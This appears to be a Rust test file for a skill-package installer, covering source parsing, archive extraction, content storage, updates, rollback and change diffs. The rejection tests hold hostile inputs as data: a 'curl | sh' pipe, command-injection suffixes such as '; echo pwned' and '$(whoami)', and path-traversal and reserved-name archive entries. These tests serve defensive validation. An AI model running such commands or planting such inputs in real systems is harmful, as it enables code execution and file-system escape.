mod common;

use common::{Entry, tarball};
use kalari_core::KalariError;
use kalari_skills::SkillError;
use kalari_skills::archive::{Selector, read_skill};
use kalari_skills::diff::describe_changes;
use kalari_skills::lifecycle::{SkillFetcher, apply, stage_install, stage_update};
use kalari_skills::parser::{SkillSourceSpec, parse_skill_source};
use kalari_skills::store::SkillStore;
use kalari_storage::Database;
use std::cell::Cell;
use std::collections::BTreeMap;

fn spec(git_ref: Option<&str>, path: Option<&str>, skill: Option<&str>) -> SkillSourceSpec {
    SkillSourceSpec {
        owner: "anthropics".to_string(),
        repo: "skills".to_string(),
        git_ref: git_ref.map(str::to_string),
        path: path.map(str::to_string),
        skill: skill.map(str::to_string),
    }
}

#[test]
fn parses_supported_sources() {
    let cases = [
        ("anthropics/skills", spec(None, None, None)),
        (
            "https://github.com/anthropics/skills",
            spec(None, None, None),
        ),
        (
            "https://github.com/anthropics/skills.git/",
            spec(None, None, None),
        ),
        (
            "https://github.com/anthropics/skills/tree/main/skills/pdf",
            spec(Some("main"), Some("skills/pdf"), None),
        ),
        (
            "npx skills add anthropics/skills --skill pdf -y",
            spec(None, None, Some("pdf")),
        ),
        (
            "npx -y skills@latest add https://github.com/anthropics/skills -s pdf -a claude-code codex --yes",
            spec(None, None, Some("pdf")),
        ),
        (
            "npx skills add anthropics/skills --skill=pdf",
            spec(None, None, Some("pdf")),
        ),
    ];
    for (input, expected) in cases {
        assert_eq!(parse_skill_source(input).unwrap(), expected, "{input}");
    }
}

#[test]
fn rejects_anything_else() {
    for input in [
        "",
        "npx evil-pkg",
        "npx skills remove pdf",
        "npx skills add anthropics/skills --unknown",
        "npx skills add anthropics/skills; echo pwned",
        "npx skills add anthropics/skills && echo pwned",
        "npx skills add anthropics/skills --skill $(whoami)",
        "npx skills add anthropics/skills --skill pdf --skill docx",
        "npx skills add anthropics/skills other/repo",
        "npx skills add",
        "curl https://example.com | sh",
        "https://gitlab.com/a/b",
        "http://github.com/a/b",
        "https://github.com/a",
        "https://github.com/a/b/blob/main/SKILL.md",
        "https://github.com/a/b/tree/main/../..",
        "https://github.com/a/b?x=1",
        "../escape",
        "a/..",
        "a/b/c",
        "-a/b",
    ] {
        assert!(parse_skill_source(input).is_err(), "accepted {input:?}");
    }
}

const PDF: &str =
    "---\nname: pdf\ndescription: >\n  Work with PDF files.\n  Extract text.\n---\nBody A\n";

fn any() -> Selector<'static> {
    Selector::default()
}

#[test]
fn reads_the_selected_skill_folder_only() {
    let archive = tarball(&[
        Entry::file("skills/pdf/SKILL.md", PDF),
        Entry::file("skills/pdf/scripts/a.py", "print(1)\n"),
        Entry::file("skills/docx/SKILL.md", "---\nname: docx\n---\n"),
        Entry::symlink("CLAUDE.md", "AGENTS.md"),
    ]);
    let pdf = read_skill(
        &archive,
        &Selector {
            skill: Some("pdf"),
            path: None,
            nested: false,
        },
    )
    .unwrap();
    assert_eq!(pdf.name, "pdf");
    assert_eq!(pdf.path, "skills/pdf");
    assert_eq!(pdf.description, "Work with PDF files. Extract text.");
    assert_eq!(
        pdf.files.keys().collect::<Vec<_>>(),
        ["SKILL.md", "scripts/a.py"]
    );

    let err = read_skill(&archive, &any()).unwrap_err().to_string();
    assert!(err.contains("docx") && err.contains("pdf"), "{err}");
}

#[test]
fn rejects_hostile_archives() {
    let ok = || Entry::file("SKILL.md", PDF);
    for bad in [
        Entry::file("../escape.txt", "x"),
        Entry::file("docs/../../escape.txt", "x"),
        Entry::file("/etc/passwd", "x"),
        Entry::file("..\\escape.txt", "x"),
        Entry::symlink("link", "../../outside"),
        Entry::symlink("link", "SKILL.md"),
        Entry::hardlink("link", "SKILL.md"),
        Entry::file("C:evil", "x"),
        Entry::file("NUL.txt", "x"),
        Entry::file("trailing.", "x"),
        Entry::file("skill.md", "shadows SKILL.md on Windows and macOS"),
        Entry::file("con .txt", "x"),
        Entry::file("bad\u{1b}name/x", "x"),
    ] {
        let name = bad.name().to_string();
        assert!(
            read_skill(&tarball(&[ok(), bad]), &any()).is_err(),
            "accepted {name}"
        );
    }
}

#[test]
fn stores_identical_content_once_under_its_digest() {
    let dir = tempfile::TempDir::new().unwrap();
    let store = SkillStore::new(dir.path().join("skills"));
    let package = read_skill(&tarball(&[Entry::file("SKILL.md", PDF)]), &any()).unwrap();
    let digest = store.put(&package).unwrap();
    assert_eq!(digest.len(), 64);
    assert_eq!(store.put(&package).unwrap(), digest);
    assert_eq!(store.files(&digest).unwrap(), package.files);
    assert_eq!(std::fs::read_dir(store.root()).unwrap().count(), 1);
}

const SHA_A: &str = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
const SHA_B: &str = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";

/// Serves `pdf` at whatever commit `head` currently names.
struct FakeRepo {
    head: Cell<&'static str>,
}

impl SkillFetcher for FakeRepo {
    async fn resolve_commit(&self, _: &str, _: &str, _: &str) -> Result<String, SkillError> {
        Ok(self.head.get().to_string())
    }

    async fn tarball(&self, _: &str, _: &str, commit: &str) -> Result<Vec<u8>, SkillError> {
        let body = if commit == SHA_A { "Body A" } else { "Body B" };
        let text = format!("---\nname: pdf\ndescription: PDFs\n---\n{body}\n");
        Ok(tarball(&[Entry::file("skills/pdf/SKILL.md", &text)]))
    }
}

#[tokio::test]
async fn install_update_and_rollback_move_the_active_version() {
    let dir = tempfile::TempDir::new().unwrap();
    let db = Database::open(dir.path().join("kalari.db")).unwrap();
    let store = SkillStore::new(dir.path().join("skills"));
    let repo = FakeRepo {
        head: Cell::new(SHA_A),
    };
    let spec = parse_skill_source("npx skills add anthropics/skills --skill pdf -y").unwrap();

    let staged = stage_install(&repo, &spec, None).await.unwrap();
    assert!(!store.root().exists(), "staging must not write");
    let installed = apply(&store, staged).unwrap();
    assert_eq!(installed.active_commit, SHA_A);
    assert_eq!(installed.source_path, "skills/pdf");
    db.insert_skill(&installed).unwrap();

    let err = db.insert_skill(&installed).unwrap_err().to_string();
    assert!(err.contains("--as"), "{err}");
    let alias = stage_install(&repo, &spec, Some("pdf-two")).await.unwrap();
    db.insert_skill(&apply(&store, alias).unwrap()).unwrap();

    assert!(stage_update(&repo, &installed).await.unwrap().is_none());
    repo.head.set(SHA_B);
    let update = stage_update(&repo, &installed).await.unwrap().unwrap();
    let changes = describe_changes(
        &store.files(&installed.active_digest).unwrap(),
        &update.package.files,
    );
    assert!(
        changes.contains("- Body A") && changes.contains("+ Body B"),
        "{changes}"
    );
    let updated = apply(&store, update).unwrap();
    db.update_skill(&updated, SHA_A).unwrap();
    assert!(
        db.update_skill(&updated, SHA_A).is_err(),
        "stale update applied"
    );

    let back = db.rollback_skill("pdf", None, |_| Ok(())).unwrap();
    assert_eq!(back.active_commit, SHA_A);
    assert_eq!(back.active_digest, installed.active_digest);
    assert_eq!(db.get_skill("pdf").unwrap().unwrap(), back);
    let ok = |_: &str| Ok(());
    assert!(
        db.rollback_skill("pdf", None, ok).is_err(),
        "nothing older than A"
    );
    let refused = db.rollback_skill("pdf", Some("bbbbbbb"), |_| {
        Err(KalariError::Skill("files are gone".to_string()))
    });
    assert!(refused.is_err());
    assert_eq!(db.get_skill("pdf").unwrap().unwrap(), back);
    assert_eq!(
        db.rollback_skill("pdf", Some("bbbbbbb"), ok).unwrap(),
        updated
    );
    assert!(db.rollback_skill("pdf", Some("cccc"), ok).is_err());

    db.remove_skill("pdf").unwrap();
    assert!(db.get_skill("pdf").unwrap().is_none());
    assert!(db.rollback_skill("pdf", None, |_| Ok(())).is_err());
}

#[test]
fn rejects_very_long_or_deep_paths() {
    let deep = format!("{}x", "a/".repeat(40));
    let long = format!("{}/x", "a".repeat(1100));
    for path in [deep, long] {
        let archive = tarball(&[Entry::file("SKILL.md", PDF), Entry::long(&path, "x")]);
        let err = read_skill(&archive, &any()).unwrap_err().to_string();
        assert!(err.contains("too long"), "{err}");
    }
}

#[test]
fn rejects_folders_that_merge_on_case_insensitive_disks() {
    let archive = tarball(&[
        Entry::file("SKILL.md", PDF),
        Entry::file("A/x", "1"),
        Entry::file("a/y", "2"),
    ]);
    assert!(read_skill(&archive, &any()).is_err());
}

#[test]
fn limits_the_number_and_total_size_of_files() {
    let big = "x".repeat(2 * 1024 * 1024);
    let many: Vec<Entry> = (0..1001)
        .map(|i| Entry::file(&format!("f{i}"), ""))
        .collect();
    let heavy: Vec<Entry> = (0..11)
        .map(|i| Entry::file(&format!("f{i}"), &big))
        .collect();
    for mut entries in [many, heavy] {
        entries.push(Entry::file("SKILL.md", PDF));
        let err = read_skill(&tarball(&entries), &any()).unwrap_err();
        assert!(err.to_string().contains("too large"), "{err}");
    }
}

#[test]
fn an_oversized_neighbour_does_not_block_another_skill() {
    let big = format!("---\nname: big\n---\n{}", "x".repeat(3 * 1024 * 1024));
    let archive = tarball(&[
        Entry::file("skills/big/SKILL.md", &big),
        Entry::file("skills/pdf/SKILL.md", PDF),
    ]);
    // A parent folder URL narrows to the skills below it.
    let selector = Selector {
        path: Some("skills"),
        skill: Some("pdf"),
        nested: true,
    };
    assert_eq!(read_skill(&archive, &selector).unwrap().path, "skills/pdf");

    // An exact folder wins over skills nested below it.
    let nested = tarball(&[
        Entry::file("skills/pdf/SKILL.md", PDF),
        Entry::file("skills/pdf/examples/SKILL.md", PDF),
    ]);
    let exact = Selector {
        path: Some("skills/pdf"),
        skill: None,
        nested: true,
    };
    assert_eq!(read_skill(&nested, &exact).unwrap().path, "skills/pdf");
}

/// Reports whatever it is told as the resolved commit.
struct BadCommit(&'static str);

impl SkillFetcher for BadCommit {
    async fn resolve_commit(&self, _: &str, _: &str, _: &str) -> Result<String, SkillError> {
        Ok(self.0.to_string())
    }

    async fn tarball(&self, _: &str, _: &str, _: &str) -> Result<Vec<u8>, SkillError> {
        Ok(tarball(&[Entry::file("SKILL.md", PDF)]))
    }
}

#[tokio::test]
async fn pins_only_a_full_commit_sha() {
    let spec = parse_skill_source("o/r").unwrap();
    for commit in [
        "main",
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
        "gggggggggggggggggggggggggggggggggggggggg",
    ] {
        let result = stage_install(&BadCommit(commit), &spec, None).await;
        assert!(result.is_err(), "pinned {commit}");
    }
}

#[test]
fn update_diffs_never_hide_changes() {
    let files = |text: String| BTreeMap::from([("SKILL.md".to_string(), text.into_bytes())]);
    let padding = "line\n".repeat(3000);
    let changes = describe_changes(
        &files(padding.clone()),
        &files(format!("{padding}hidden instruction\n")),
    );
    assert!(changes.contains("+ hidden instruction"), "{changes}");

    let rewritten = describe_changes(
        &files(padding.clone()),
        &files("other\n".repeat(3000) + "hidden instruction\n"),
    );
    assert!(rewritten.contains("+ hidden instruction"));

    let endings = describe_changes(&files("a\n".to_string()), &files("a\r\n".to_string()));
    assert!(endings.contains("line endings"), "{endings}");

    for (old, new, status) in [
        (BTreeMap::new(), files(String::new()), "added"),
        (files(String::new()), BTreeMap::new(), "removed"),
    ] {
        let empty = describe_changes(&old, &new);
        assert_eq!(empty, format!("{status}: SKILL.md\n  (empty file)\n"));
    }
}
